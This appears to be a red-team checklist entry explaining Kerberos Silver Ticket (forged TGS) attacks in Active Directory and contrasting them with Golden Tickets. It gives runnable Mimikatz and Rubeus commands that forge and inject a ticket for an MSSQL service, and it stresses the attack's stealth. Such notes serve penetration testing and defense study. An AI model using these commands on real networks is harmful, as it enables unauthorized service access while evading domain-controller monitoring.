> [!CHECK] **Silver Ticket (TGS Forgery)**
> - [ ] Forge a Kerberos Ticket Granting Service (TGS) to access a specific service on a specific host without ever contacting the Domain Controller.
> 
> > [!ATTENTION] Critical Requirement & Scope
> > - **Requirement**: Requires the NTLM hash (or AES key) of the **service account** (e.g., MSSQL, CIFS, HTTP, HOST), *not* the `krbtgt` account.
> > - **Scope**: Unlike a Golden Ticket, this does **not** grant domain-wide access. It only grants access to the targeted service on the targeted host.
> > - **Stealth**: Because it is forged locally and never requests a ticket from the KDC, it generates **no traffic to the Domain Controller**, making it highly stealthy.
> 
> > [!EXAMPLE] Mimikatz Execution
> > ```powershell
> > # Forge a TGS for a specific service (e.g., MSSQL) and inject it into memory (/ptt)
> > # Note: Mimikatz uses the 'kerberos::golden' module for both TGT and TGS forgery. 
> > # The addition of /target and /service flags is what makes it a Silver Ticket.
> > kerberos::golden /user:FakeAdmin /domain:corp.local /sid:S-1-5-21-<DOMAIN_SID> /target:sql.corp.local /service:MSSQLSvc /rc4:<ServiceAccount_NTLM_Hash> /id:500 /ptt
> > ```
> 
> > [!SUCCESS] Rubeus Alternative (Modern & Evasive)
> > ```powershell
> > # Forge and inject a Silver Ticket using Rubeus
> > Rubeus.exe silver /service:MSSQLSvc/sql.corp.local /rc4:<ServiceAccount_NTLM_Hash> /user:FakeAdmin /domain:corp.local /sid:S-1-5-21-<DOMAIN_SID> /ptt
> > ```
> 
> > [!QUESTION] Golden vs. Silver Ticket?
> > - **Golden Ticket** = Forges a **TGT** (requires `krbtgt` hash) → Grants access to *any* service in the domain.
> > - **Silver Ticket** = Forges a **TGS** (requires *service account* hash) → Grants access to *one specific service* on *one specific host*. No DC contact required.